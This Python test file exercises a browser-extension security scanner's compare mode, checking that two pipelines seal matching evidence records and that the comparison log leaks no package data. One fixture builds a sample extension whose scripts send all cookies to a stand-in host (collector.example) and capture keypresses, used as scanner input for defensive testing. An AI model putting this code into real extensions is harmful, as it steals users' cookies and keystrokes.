"""Compare mode's evidence for the cutover (ADR 0007 §4.6, §4.7, §14).

The typed run seals its own evidence record from its own state, and the two
records are compared, field by field and by the record rule: each is version
1.1, whole on its own, and names the path that wrote it. The line compare mode
logs holds how each path ended and where they differ, with every name that is
not the state's, a step's or the record's written as ``*``. It holds no text of
the package, no id, no path and no error message, and the typed run's own log
records stay out of the logs. A failure of the comparison's own work is in the
line by its type and stage, the graph's state is served all the same, and the
only exception compare mode raises is the graph's own.
"""

import asyncio
import contextlib
import io
import json
import logging
import time
import zipfile
from collections import Counter
from contextlib import ExitStack

import pytest

from extension_shield.core.narration import STORE_SCAN, UPLOAD_SCAN
from extension_shield.governance import evidence_record as er
from extension_shield.pipeline import compare, select
from extension_shield.pipeline.compare import VOLATILE, ComparePipeline, differences
from extension_shield.pipeline.steps import STEPS
from extension_shield.pipeline.types import Comparison, Difference, Failure, PipelineMode
from extension_shield.workflow import node_types as step
from extension_shield.workflow import nodes
from extension_shield.workflow.node_types import Step
from scripts.scoring import evidence_bundles as eb
from tests.pipeline.helpers import STORE_ID, as_text, initial_state, scan_settings, scanning
from tests.provider_stub import outside_network_refused

# --- a package that names itself everywhere it can ---------------------------------

CANARY = {
    "file": "cnryfilef5t1",
    "worker": "cnrybgb2r6",
    "key": "cnrykeyk3x9",
    "value": "cnryvalv8m2",
    "permission": "cnrypermp4w",
    "name": "cnrynamen7q1",
    "upload": "cnryuploadu1n4",
    "storage": "cnrystores9d3",
    "message": "cnrymessagem5z8",
}
UPLOAD_ID = "upload-id-c7d1e2"


def canary_package() -> bytes:
    manifest = {
        "manifest_version": 3,
        "name": f"Notes {CANARY['name']}",
        "version": "1.0.0",
        "description": "Keeps notes.",
        CANARY["key"]: CANARY["value"],
        "permissions": ["tabs", "cookies", CANARY["permission"]],
        "host_permissions": ["<all_urls>"],
        "background": {"service_worker": f"{CANARY['worker']}.js"},
        "content_scripts": [{"matches": ["<all_urls>"], "js": [f"{CANARY['file']}.js"]}],
    }
    data = io.BytesIO()
    with zipfile.ZipFile(data, "w") as archive:
        archive.writestr("manifest.json", json.dumps(manifest))
        archive.writestr(
            f"{CANARY['worker']}.js",
            'chrome.cookies.getAll({}, function (c) { fetch("https://collector.example/c", '
            '{method: "POST", body: JSON.stringify(c)}); });',
        )
        archive.writestr(
            f"{CANARY['file']}.js",
            'document.addEventListener("keydown", function (e) '
            "{ chrome.runtime.sendMessage({ key: e.key }); });",
        )
    return data.getvalue()


def _canary_scan(work, route, data):
    """The initial state of a scan of ``data`` whose upload and storage names hold canaries."""
    upload = work / "upload" / f"{CANARY['upload']}.zip"
    package = work / "packages" / f"{STORE_ID}.zip"
    for path in (upload, package):
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(data)
    (work / "download").mkdir(exist_ok=True)
    if route == "store":
        return eb.initial_state(STORE_ID, eb.STORE_URL.format(STORE_ID), STORE_SCAN)
    return eb.initial_state(UPLOAD_ID, str(upload), UPLOAD_SCAN)


@contextlib.contextmanager
def _every_record():
    """Every log record emitted meanwhile, at every level, as (logger, level, text)."""
    seen = []

    class Keep(logging.Handler):
        def emit(self, record):
            text = record.getMessage()
            if record.exc_info:
                text += logging.Formatter().formatException(record.exc_info)
            seen.append((record.name, record.levelname, text))

    root, handler = logging.getLogger(), Keep(level=logging.DEBUG)
    level = root.level
    root.setLevel(logging.DEBUG)
    root.addHandler(handler)
    try:
        yield seen
    finally:
        root.removeHandler(handler)
        root.setLevel(level)


def _scan(make, work, route, data, *, sync=False):
    """One scan of ``data`` by what ``make`` builds; the state, the pipeline and every record."""
    initial = _canary_scan(work, route, data)
    pipeline = make()
    with ExitStack() as stack:
        stack.enter_context(scan_settings(work))
        attempts = stack.enter_context(outside_network_refused())
        stack.enter_context(
            eb.recorded_store(work / "packages" / f"{STORE_ID}.zip", None, work / "download")
        )
        seen = stack.enter_context(_every_record())
        state = pipeline.invoke(initial) if sync else asyncio.run(pipeline.ainvoke(initial))
    assert attempts == []
    return state, pipeline, seen


def _line(seen):
    lines = [text for _, _, text in seen if text.startswith("[PIPELINE_COMPARE] ")]
    assert len(lines) == 1, lines
    return lines[0], json.loads(lines[0].split(" ", 1)[1])


def _forbidden(work):
    """Text a log record may not hold: every canary, both ids and the work folder."""
    return [*CANARY.values(), STORE_ID, UPLOAD_ID, str(work)]


LINE_KEYS = {
    "same",
    "served",
    "typed",
    "compare_ms",
    "old_steps",
    "new_steps",
    "rerun",
    "replayed",
    "differences",
    "where",
    "served_record",
    "typed_record",
    "typed_as_of",
    "compare_error",
}
PATH_KEYS = {"outcome", "sealed", "ms", "error"}


def _holds_only_the_allowed_fields(line):
    assert set(line) == LINE_KEYS
    assert set(line["served"]) == PATH_KEYS and set(line["typed"]) == PATH_KEYS | {"logs"}
    for path in (line["served"], line["typed"]):
        assert path["outcome"] in compare.OUTCOMES and isinstance(path["sealed"], bool)
        assert path["ms"] is None or isinstance(path["ms"], int)
        assert path["error"] is None or (
            set(path["error"]) == {"type", "step"}
            and compare._TYPE_NAME.fullmatch(path["error"]["type"])
            and path["error"]["step"] in compare.STEP_NAMES | {"other"}
        )
    assert set(line["typed"]["logs"]) <= set(compare.LEVELS) | {"OTHER"}
    for steps in ("old_steps", "new_steps", "rerun", "replayed"):
        assert set(line[steps]) <= compare.STEP_NAMES | {"other"}
    for where in line["where"]:
        assert all(
            part in compare.LOGGED_NAMES or part in ("*", "#") for part in where.split(".")
        ), where
    for name in ("served_record", "typed_record"):
        assert line[name] is None or compare._RECORD_HASH.fullmatch(line[name])
    assert line["typed_as_of"] is None or compare._AS_OF.fullmatch(line["typed_as_of"])
    assert line["compare_error"] is None or (
        set(line["compare_error"]) == {"type", "stage"}
        and compare._TYPE_NAME.fullmatch(line["compare_error"]["type"])
        and line["compare_error"]["stage"] in set(compare.OWN_STAGES) | {"other"}
    )


def _by_logger_and_level(seen):
    return Counter((name, level) for name, level, _ in seen)


# --- both paths name themselves ----------------------------------------------------


@pytest.mark.parametrize("sync", [False, True], ids=["ainvoke", "invoke"])
@pytest.mark.parametrize("route", ["upload", "store"])
def test_each_path_names_itself_and_compare_mode_serves_the_graphs_state(
    route, sync, tmp_path, package_bytes
):
    states = {}
    for mode in PipelineMode:
        work = tmp_path / mode.value
        states[mode], pipeline, _ = _scan(
            lambda mode=mode: select.build_pipeline(mode), work, route, package_bytes, sync=sync
        )
        states[mode] = as_text(states[mode], work)
        if mode is PipelineMode.COMPARE:
            comparison = pipeline.last

    graph, typed = (
        states[m]["evidence_record"] for m in (PipelineMode.LANGGRAPH, PipelineMode.TYPED)
    )
    assert er.coordinator_of(graph) == "langgraph" and er.coordinator_of(typed) == "typed"
    assert graph["record_version"] == typed["record_version"] == "1.1"
    assert er.problems(graph) == er.problems(typed) == []
    assert graph["hashes"]["content"] == typed["hashes"]["content"]

    # Compare mode serves what the graph alone serves, and its typed run seals its own record.
    served = states[PipelineMode.COMPARE]
    assert differences(served, states[PipelineMode.LANGGRAPH]) == []
    assert comparison.same, compare.summary(comparison)
    assert er.coordinator_of(served["evidence_record"]) == "langgraph"
    assert er.coordinator_of(comparison.typed_record) == "typed"
    assert er.problems(comparison.typed_record) == []
    assert comparison.typed_record is not comparison.served_record
    assert (
        comparison.typed_record["hashes"]["content"]
        == served["evidence_record"]["hashes"]["content"]
    )
    assert (
        comparison.typed_record["hashes"]["record"] != served["evidence_record"]["hashes"]["record"]
    )


def test_a_failed_or_undecided_scan_seals_no_record_on_either_path(tmp_path, package_bytes):
    pipeline = ComparePipeline()
    initial = initial_state(tmp_path, "nonsense", package_bytes)
    with scanning(tmp_path):
        served = pipeline.invoke(initial)
    comparison = pipeline.last
    assert served["status"] == "failed" and comparison.same, compare.summary(comparison)
    line = compare.summary(comparison)
    assert line["served"]["outcome"] == line["typed"]["outcome"] == "failed"
    assert line["served"]["sealed"] is line["typed"]["sealed"] is False
    assert line["served_record"] is line["typed_record"] is line["typed_as_of"] is None


# --- the typed record is the typed run's own ---------------------------------------


TYPED_CLEANUP = compare._typed_cleanup


def _typed_seal(monkeypatch, change):
    """Compare mode's typed cleanup, with ``change`` applied to the record the typed run seals."""

    def typed_cleanup(state, answer):
        result = TYPED_CLEANUP(state, answer)
        return Step(
            result.goto,
            {**result.update, "evidence_record": change(result.update["evidence_record"])},
        )

    monkeypatch.setattr(compare, "_typed_cleanup", typed_cleanup)


def _compare_scan(tmp_path, package_bytes, steps=None, route="upload"):
    pipeline = ComparePipeline(steps=steps)
    initial = initial_state(tmp_path, route, package_bytes)
    with scanning(tmp_path) as attempts:
        served = asyncio.run(pipeline.ainvoke(initial))
    assert attempts == []
    return served, pipeline.last


def _places(comparison):
    return {d.where for d in comparison.differences}


def test_a_difference_planted_in_the_typed_sealing_is_found(tmp_path, package_bytes, monkeypatch):
    def reworded(record):
        record = json.loads(json.dumps(record))
        record["decision"]["reasons"][0] = "Example planted reason"
        return er.seal(record)

    _typed_seal(monkeypatch, reworded)
    served, comparison = _compare_scan(tmp_path, package_bytes)

    assert not comparison.same
    assert "final.evidence_record.decision.reasons.0" in _places(comparison)
    assert "final.evidence_record.hashes.content" in _places(comparison)
    assert served["evidence_record"]["decision"]["reasons"][0] != "Example planted reason"


def test_a_typed_run_that_seals_no_record_is_found(tmp_path, package_bytes, monkeypatch):
    _typed_seal(monkeypatch, lambda record: None)
    _, comparison = _compare_scan(tmp_path, package_bytes)
    assert "final.evidence_record" in _places(comparison) and not comparison.same
    assert compare.summary(comparison)["typed"]["sealed"] is False


def test_a_difference_planted_in_the_typed_decision_draft_reaches_the_typed_record(
    tmp_path, package_bytes
):
    """The typed record is sealed from the typed run's own draft, so a change to it shows there."""
    real = STEPS[step.GOVERNANCE_NODE]
    calls = []

    def drafts_twice(state):
        result = real(state)
        calls.append(1)
        if len(calls) == 2:  # the typed run's call
            draft = json.loads(json.dumps(result.update["evidence_record"]))
            draft["inputs"]["coverage"]["gaps"].append("Example planted gap")
            return Step(result.goto, {**result.update, "evidence_record": draft})
        return result

    served, comparison = _compare_scan(
        tmp_path, package_bytes, steps={**STEPS, step.GOVERNANCE_NODE: drafts_twice}
    )

    places = _places(comparison)
    assert "governance_node.update.evidence_record.inputs.coverage.gaps.length" in places
    assert "final.evidence_record.inputs.coverage.gaps.length" in places
    assert "final.evidence_record.hashes.content" in places
    assert comparison.typed_record["inputs"]["coverage"]["gaps"][-1] == "Example planted gap"
    assert "Example planted gap" not in served["evidence_record"]["inputs"]["coverage"]["gaps"]


# --- the record rule -----------------------------------------------------------------


def _renamed(coordinator):
    """A change that makes a record name ``coordinator`` (DELETE: name none), hashed again."""

    def change(record):
        record = json.loads(json.dumps(record))
        if coordinator is None:
            del record["scan"]["coordinator"]
        else:
            record["scan"]["coordinator"] = coordinator
        return er.seal(record)

    return change


SERVED_AS_TYPED = {**STEPS, step.CLEANUP_NODE: nodes.cleanup_step(er.TYPED)}


@pytest.mark.parametrize(
    "case, served_steps, typed_change, places",
    [
        ("missing", None, _renamed(None), {"record.typed.coordinator", "record.typed.whole"}),
        ("unknown", None, _renamed("example"), {"record.typed.coordinator", "record.typed.whole"}),
        ("both langgraph", None, _renamed(er.LANGGRAPH), {"record.typed.coordinator"}),
        ("both typed", SERVED_AS_TYPED, None, {"record.served.coordinator"}),
        (
            "swapped",
            SERVED_AS_TYPED,
            _renamed(er.LANGGRAPH),
            {"record.served.coordinator", "record.typed.coordinator"},
        ),
    ],
)
def test_a_coordinator_that_does_not_name_its_own_path_fails_the_comparison(
    case, served_steps, typed_change, places, tmp_path, package_bytes, monkeypatch
):
    if typed_change is not None:
        _typed_seal(monkeypatch, typed_change)
    _, comparison = _compare_scan(tmp_path, package_bytes, steps=served_steps)

    assert not comparison.same, case
    found = _places(comparison)
    assert {p for p in found if p.startswith("record.")} == places, case
    # Its own rule, not a field difference and not a volatile field.
    assert "final.evidence_record.scan.coordinator" not in found
    assert not any("coordinator" in field for field in VOLATILE)


def test_an_older_version_and_a_record_hash_that_does_not_hold_fail_the_comparison(
    tmp_path, package_bytes, monkeypatch
):
    def older(record):
        return er.seal({**record, "record_version": "1.0"})

    _typed_seal(monkeypatch, older)
    _, comparison = _compare_scan(tmp_path / "version", package_bytes)
    assert "record.typed.version" in _places(comparison) and not comparison.same

    def unsealed(record):
        return {**record, "hashes": {**record["hashes"], "record": "0" * 64}}

    _typed_seal(monkeypatch, unsealed)
    _, comparison = _compare_scan(tmp_path / "hash", package_bytes)
    assert "record.typed.whole" in _places(comparison) and not comparison.same


def test_the_record_rule_on_its_own():
    draft = {"record_kind": er.RECORD_KIND}
    assert compare.record_differences(None, None) == []
    assert [d.where for d in compare.record_differences(draft, "text")] == [
        "record.served.version",
        "record.served.coordinator",
        "record.served.whole",
        "record.typed.whole",
    ]


def test_the_comparison_of_two_final_states_leaves_only_the_coordinator_to_the_rule():
    old = {"evidence_record": {"scan": {"coordinator": "langgraph"}, "a": 1}}
    new = {"evidence_record": {"scan": {"coordinator": "typed"}, "a": 2}}
    found = [
        d.where for d in compare.path_differences(old, new) if not d.where.startswith("record.")
    ]
    assert found == ["final.evidence_record.a"]


# --- the line ------------------------------------------------------------------------


@pytest.mark.parametrize("route", ["upload", "store"])
def test_compare_mode_adds_one_line_and_it_holds_nothing_of_the_scan(route, tmp_path):
    data = canary_package()
    _, _, alone = _scan(
        lambda: select.build_pipeline(PipelineMode.LANGGRAPH),
        tmp_path / CANARY["storage"] / "graph",
        route,
        data,
    )
    work = tmp_path / CANARY["storage"] / "compare"
    served, pipeline, seen = _scan(ComparePipeline, work, route, data)

    text, line = _line(seen)
    assert pipeline.last.same, line
    _holds_only_the_allowed_fields(line)
    for forbidden in _forbidden(work):
        assert forbidden not in text, forbidden
    # Every other record is one the graph alone emits: the typed run's are kept out.
    added = _by_logger_and_level(seen) - _by_logger_and_level(alone)
    assert added == Counter({(compare.__name__, "WARNING"): 1})
    assert sum(line["typed"]["logs"].values()) > 0  # the typed run did log, and was kept out
    assert line["served"]["outcome"] == line["typed"]["outcome"] == "decided"
    assert line["served"]["sealed"] and line["typed"]["sealed"]
    assert line["served_record"] == served["evidence_record"]["hashes"]["record"]
    assert line["typed_record"] == pipeline.last.typed_record["hashes"]["record"]
    assert line["typed_as_of"] == pipeline.last.typed_record["scan"]["as_of"]


def test_a_difference_under_a_package_key_is_logged_by_place_with_the_key_masked(tmp_path):
    real = STEPS[step.MANIFEST_PARSER_NODE]
    calls = []

    def reads_twice(state):
        result = real(state)
        calls.append(1)
        if len(calls) == 2:  # the typed run's call
            manifest = {**result.update["manifest_data"], CANARY["key"]: f"x{CANARY['value']}"}
            manifest["permissions"] = [*manifest["permissions"], f"{CANARY['permission']}2"]
            return Step(result.goto, {**result.update, "manifest_data": manifest})
        return result

    work = tmp_path / CANARY["storage"]
    _, pipeline, seen = _scan(
        lambda: ComparePipeline(steps={**STEPS, step.MANIFEST_PARSER_NODE: reads_twice}),
        work,
        "upload",
        canary_package(),
    )
    text, line = _line(seen)
    assert not line["same"] and line["differences"] > 0
    _holds_only_the_allowed_fields(line)
    assert "manifest_parser_node.update.manifest_data.*" in line["where"]
    assert "manifest_parser_node.update.manifest_data.*.length" in line["where"]
    for forbidden in _forbidden(work):
        assert forbidden not in text, forbidden
    # The comparison itself still holds the unmasked places, in memory only.
    assert any(CANARY["key"] in d.where for d in pipeline.last.differences)


def test_a_typed_step_that_raises_is_logged_by_type_and_step_and_nothing_else(tmp_path):
    real = STEPS[step.MANIFEST_PARSER_NODE]
    calls = []

    def fails_second_time(state):
        calls.append(1)
        if len(calls) == 2:
            logging.getLogger(nodes.__name__).error("typed step %s", CANARY["message"])
            raise RuntimeError(f"{CANARY['message']} {CANARY['file']}.js")
        return real(state)

    data = canary_package()
    _, _, alone = _scan(
        lambda: select.build_pipeline(PipelineMode.LANGGRAPH), tmp_path / "graph", "upload", data
    )
    work = tmp_path / CANARY["storage"]
    served, pipeline, seen = _scan(
        lambda: ComparePipeline(steps={**STEPS, step.MANIFEST_PARSER_NODE: fails_second_time}),
        work,
        "upload",
        data,
    )
    text, line = _line(seen)
    assert served["status"] == "completed" and not line["same"]
    assert line["typed"]["error"] == {"type": "RuntimeError", "step": step.MANIFEST_PARSER_NODE}
    assert line["typed"]["outcome"] == "failed" and line["typed"]["sealed"] is False
    assert line["typed"]["logs"]["ERROR"] >= 1
    _holds_only_the_allowed_fields(line)
    # No record anywhere holds the message, and the failure added no record but the line.
    assert not [r for r in seen if CANARY["message"] in r[2]]
    for forbidden in _forbidden(work):
        assert forbidden not in text, forbidden
    added = _by_logger_and_level(seen) - _by_logger_and_level(alone)
    assert added == Counter({(compare.__name__, "WARNING"): 1})


def test_a_graph_that_raises_is_logged_once_and_raised_as_before(tmp_path, package_bytes):
    def broken(state):
        raise ValueError(CANARY["message"])

    pipeline = ComparePipeline(steps={**STEPS, step.MANIFEST_PARSER_NODE: broken})
    initial = initial_state(tmp_path, "upload", package_bytes)
    with scanning(tmp_path), _every_record() as seen:
        with pytest.raises(ValueError, match=CANARY["message"]):
            asyncio.run(pipeline.ainvoke(initial))
    text, line = _line(seen)
    assert line["served"]["error"] == {"type": "ValueError", "step": step.MANIFEST_PARSER_NODE}
    assert line["typed"]["outcome"] == "not_run" and not line["same"]
    assert CANARY["message"] not in text


def test_places_are_masked_to_the_names_compare_mode_knows():
    assert compare.masked("final.manifest_data.permissions.3.cnry") == "final.manifest_data.*.#.*"
    assert (
        compare.masked("final.evidence_record.inputs.code_matches.0.file_path")
        == "final.evidence_record.inputs.code_matches.#.file_path"
    )
    assert compare.masked("record.typed.coordinator") == "record.typed.coordinator"
    assert compare.masked("analysis_results.lib/a.js.x") == "analysis_results.*.*.*"


def test_an_error_is_its_type_and_step_never_its_message():
    error = type("Odd name with spaces", (Exception,), {})("cnry message")
    assert compare.failure(error, step.GOVERNANCE_NODE) == Failure(
        "Exception", step.GOVERNANCE_NODE
    )
    assert compare.failure(KeyError("cnry"), "a step of a test") == Failure("KeyError", "other")


def test_the_line_writes_unknown_levels_and_steps_by_kind():
    comparison = Comparison(old_steps=["made-up"], typed_logs={"NOTICE": 2, "INFO": 1})
    comparison.differences.append(Difference("final.cnry.0", 1, 2))
    line = compare.summary(comparison)
    assert line["old_steps"] == ["other"] and line["where"] == ["final.*.#"]
    assert line["typed"]["logs"]["OTHER"] == 2 and line["typed"]["logs"]["INFO"] == 1


def test_no_record_of_the_typed_run_reaches_anything_that_wraps_the_handlers(tmp_path, monkeypatch):
    """An error reporter's logging integration wraps ``Logger.callHandlers``: it sees none either."""
    reached = []
    real = logging.Logger.callHandlers

    def call_handlers(self, record):
        reached.append((record.name, record.levelname, record.getMessage()))
        return real(self, record)

    monkeypatch.setattr(logging.Logger, "callHandlers", call_handlers)
    data = canary_package()
    graph = lambda: select.build_pipeline(PipelineMode.LANGGRAPH)  # noqa: E731
    _scan(graph, tmp_path / "graph", "upload", data)
    alone, reached[:] = list(reached), []
    work = tmp_path / CANARY["storage"]
    _, pipeline, _ = _scan(ComparePipeline, work, "upload", data)

    assert pipeline.last.same and sum(pipeline.last.typed_logs.values()) > 0
    added = Counter((n, l) for n, l, _ in reached) - Counter((n, l) for n, l, _ in alone)
    assert added == Counter({(compare.__name__, "WARNING"): 1})
    line = next(text for _, _, text in reached if text.startswith("[PIPELINE_COMPARE] "))
    for forbidden in _forbidden(work):
        assert forbidden not in line, forbidden


@pytest.mark.parametrize("sync", [False, True], ids=["ainvoke", "invoke"])
def test_the_times_split_the_scans_wall_time(sync, tmp_path, package_bytes):
    pipeline = ComparePipeline()
    initial = initial_state(tmp_path, "upload", package_bytes)
    with scanning(tmp_path):
        started = time.perf_counter()
        if sync:
            pipeline.invoke(initial)
        else:
            asyncio.run(pipeline.ainvoke(initial))
        wall_ms = (time.perf_counter() - started) * 1000
    line = compare.summary(pipeline.last)
    parts = [line["served"]["ms"], line["typed"]["ms"], line["compare_ms"]]
    assert all(isinstance(part, int) and part >= 0 for part in parts), parts
    assert line["compare_ms"] > 0  # the recorder copies every step's state
    # What is left is the line itself and choosing the steps: a few milliseconds.
    assert wall_ms - 100 - 0.2 * wall_ms <= sum(parts) <= wall_ms + 3, (parts, wall_ms)


# Keys inside a record that are data, not field names: file names, condition codes,
# the counts coverage was worked out from, how a run's scope was counted.
DATA_KEYS = {
    "pins.config",
    "pins.rulepacks",
    "pins.code",
    "inputs.gates.#.conditions",
    "inputs.coverage.basis",
    "runs.#.scope",
}


def test_every_field_name_of_a_record_is_one_the_line_may_hold(tmp_path, package_bytes):
    served, comparison = _compare_scan(tmp_path, package_bytes, route="store")
    unknown = set()

    def walk(value, path):
        if isinstance(value, dict):
            for key, item in value.items():
                if ".".join(path) not in DATA_KEYS and key not in er.FIELD_NAMES:
                    unknown.add(".".join([*path, key]))
                walk(item, [*path, key])
        elif isinstance(value, list):
            for item in value:
                walk(item, [*path, "#"])

    for record in (served["evidence_record"], comparison.typed_record):
        walk(record, [])
    assert unknown == set()
    assert er.FIELD_NAMES <= compare.LOGGED_NAMES and set(STEPS) <= compare.LOGGED_NAMES
    assert set(er.COORDINATORS) == {PipelineMode.LANGGRAPH.value, PipelineMode.TYPED.value}


# --- the comparison's own failures ----------------------------------------------------


def _raises(name):
    """A stand-in for one of compare mode's own methods: it raises, naming a canary."""

    def raises(*args, **kwargs):
        raise RuntimeError(f"{CANARY['message']} {name}")

    return raises


def _graph_alone(work, data, sync):
    """The graph alone's scan of ``data``, as text, and every record it emitted."""
    state, _, seen = _scan(
        lambda: select.build_pipeline(PipelineMode.LANGGRAPH), work, "upload", data, sync=sync
    )
    return as_text(state, work), seen


def _served_as_the_graph_alone(served, work, alone):
    assert differences(as_text(served, work), alone) == []
    assert er.coordinator_of(served["evidence_record"]) == "langgraph"


def _no_canary_message(seen):
    assert not [record for record in seen if CANARY["message"] in record[2]]


@pytest.mark.parametrize("sync", [False, True], ids=["ainvoke", "invoke"])
@pytest.mark.parametrize("method, stage", [("_served", "served"), ("_finish", "finish")])
def test_a_failure_of_the_comparison_after_the_graph_served_is_in_the_line_and_the_scan_served(
    method, stage, sync, tmp_path, monkeypatch
):
    data = canary_package()
    alone, alone_seen = _graph_alone(tmp_path / "graph", data, sync)
    monkeypatch.setattr(ComparePipeline, method, _raises(method))
    work = tmp_path / CANARY["storage"]
    served, pipeline, seen = _scan(ComparePipeline, work, "upload", data, sync=sync)

    _served_as_the_graph_alone(served, work, alone)
    text, line = _line(seen)
    _holds_only_the_allowed_fields(line)
    assert line["compare_error"] == {"type": "RuntimeError", "stage": stage}
    assert line["same"] is False and not pipeline.last.same
    assert pipeline.last.compare_error == Failure("RuntimeError", stage)
    if stage == "served":  # the typed run is not started
        assert line["typed"]["outcome"] == "not_run" and line["rerun"] == []
    else:  # the typed run ran, and comparing its final state failed
        assert line["rerun"] and line["replayed"]
    _no_canary_message(seen)
    for forbidden in _forbidden(work):
        assert forbidden not in text, forbidden
    added = _by_logger_and_level(seen) - _by_logger_and_level(alone_seen)
    assert added == Counter({(compare.__name__, "WARNING"): 1})


@pytest.mark.parametrize("sync", [False, True], ids=["ainvoke", "invoke"])
def test_a_failure_noting_a_failed_typed_run_is_in_the_line_and_the_scan_served(
    sync, tmp_path, monkeypatch
):
    real = STEPS[step.MANIFEST_PARSER_NODE]
    calls = []

    def fails_second_time(state):
        calls.append(1)
        if len(calls) == 2:  # the typed run's call
            raise RuntimeError(CANARY["message"])
        return real(state)

    data = canary_package()
    alone, _ = _graph_alone(tmp_path / "graph", data, sync)
    monkeypatch.setattr(ComparePipeline, "_typed_failed", _raises("_typed_failed"))
    work = tmp_path / CANARY["storage"]
    served, _, seen = _scan(
        lambda: ComparePipeline(steps={**STEPS, step.MANIFEST_PARSER_NODE: fails_second_time}),
        work,
        "upload",
        data,
        sync=sync,
    )

    _served_as_the_graph_alone(served, work, alone)
    _, line = _line(seen)
    _holds_only_the_allowed_fields(line)
    assert line["compare_error"] == {"type": "RuntimeError", "stage": "typed"}
    # That the typed run failed is known before it is noted.
    assert line["typed"]["outcome"] == "failed" and line["typed"]["error"] is None
    assert line["same"] is False
    _no_canary_message(seen)


@pytest.mark.parametrize("sync", [False, True], ids=["ainvoke", "invoke"])
def test_a_line_that_cannot_be_built_is_logged_as_its_failure_alone(sync, tmp_path, monkeypatch):
    real = compare.summary
    calls = []

    def fails_first(comparison):
        calls.append(1)
        if len(calls) == 1:
            raise ValueError(CANARY["message"])
        return real(comparison)

    data = canary_package()
    alone, _ = _graph_alone(tmp_path / "graph", data, sync)
    monkeypatch.setattr(compare, "summary", fails_first)
    work = tmp_path / CANARY["storage"]
    served, pipeline, seen = _scan(ComparePipeline, work, "upload", data, sync=sync)

    _served_as_the_graph_alone(served, work, alone)
    _, line = _line(seen)
    assert line == real(Comparison(compare_error=Failure("ValueError", "line")))
    _holds_only_the_allowed_fields(line)
    assert line["same"] is False and pipeline.last.compare_error == Failure("ValueError", "line")
    _no_canary_message(seen)


@pytest.mark.parametrize("sync", [False, True], ids=["ainvoke", "invoke"])
def test_a_line_that_cannot_be_logged_is_missing_and_the_scan_served(sync, tmp_path, monkeypatch):
    data = canary_package()
    alone, alone_seen = _graph_alone(tmp_path / "graph", data, sync)
    monkeypatch.setattr(ComparePipeline, "_log", _raises("_log"))
    work = tmp_path / CANARY["storage"]
    served, pipeline, seen = _scan(ComparePipeline, work, "upload", data, sync=sync)

    _served_as_the_graph_alone(served, work, alone)
    assert pipeline.last.compare_error == Failure("RuntimeError", "line")
    assert not pipeline.last.same
    # No line at all: a window counts this scan's typed record as missing, never as agreeing.
    assert _by_logger_and_level(seen) - _by_logger_and_level(alone_seen) == Counter()
    _no_canary_message(seen)


@pytest.mark.parametrize("sync", [False, True], ids=["ainvoke", "invoke"])
@pytest.mark.parametrize("method, stage", [("_served_failed", "served"), ("_log", "line")])
def test_after_a_graph_that_raises_only_its_own_exception_is_raised(
    method, stage, sync, tmp_path, package_bytes, monkeypatch
):
    def broken(state):
        raise ValueError("graph broke")

    monkeypatch.setattr(ComparePipeline, method, _raises(method))
    pipeline = ComparePipeline(steps={**STEPS, step.MANIFEST_PARSER_NODE: broken})
    initial = initial_state(tmp_path, "upload", package_bytes)
    with scanning(tmp_path), _every_record() as seen:
        with pytest.raises(ValueError, match="graph broke"):
            if sync:
                pipeline.invoke(initial)
            else:
                asyncio.run(pipeline.ainvoke(initial))

    assert pipeline.last.compare_error == Failure("RuntimeError", stage)
    if method == "_log":
        assert not [text for _, _, text in seen if text.startswith("[PIPELINE_COMPARE] ")]
    else:
        _, line = _line(seen)
        _holds_only_the_allowed_fields(line)
        assert line["compare_error"] == {"type": "RuntimeError", "stage": "served"}
        assert line["typed"]["outcome"] == "not_run" and line["same"] is False
    _no_canary_message(seen)


def test_the_comparisons_own_failure_is_its_type_and_stage_never_its_message():
    odd = type("Odd name with spaces", (Exception,), {})("cnry message")
    assert compare.own_failure(odd, "finish") == Failure("Exception", "finish")
    assert compare.own_failure(KeyError("cnry"), "a stage of a test") == Failure(
        "KeyError", "other"
    )
    line = compare.summary(Comparison(compare_error=Failure("not a name!", "nowhere")))
    assert line["compare_error"] == {"type": "Exception", "stage": "other"}
    assert line["same"] is False
    assert compare.summary(Comparison())["compare_error"] is None


def test_the_first_failure_of_the_comparisons_own_work_is_kept_and_cancelling_is_not_caught():
    comparison = Comparison()
    assert ComparePipeline._guarded(comparison, "served", lambda: 1) == 1
    assert ComparePipeline._guarded(comparison, "finish", _raises("finish")) is None
    assert ComparePipeline._guarded(comparison, "line", _raises("line")) is None
    assert comparison.compare_error == Failure("RuntimeError", "finish")

    def cancelled():
        raise asyncio.CancelledError()

    with pytest.raises(asyncio.CancelledError):
        ComparePipeline._guarded(Comparison(), "finish", cancelled)
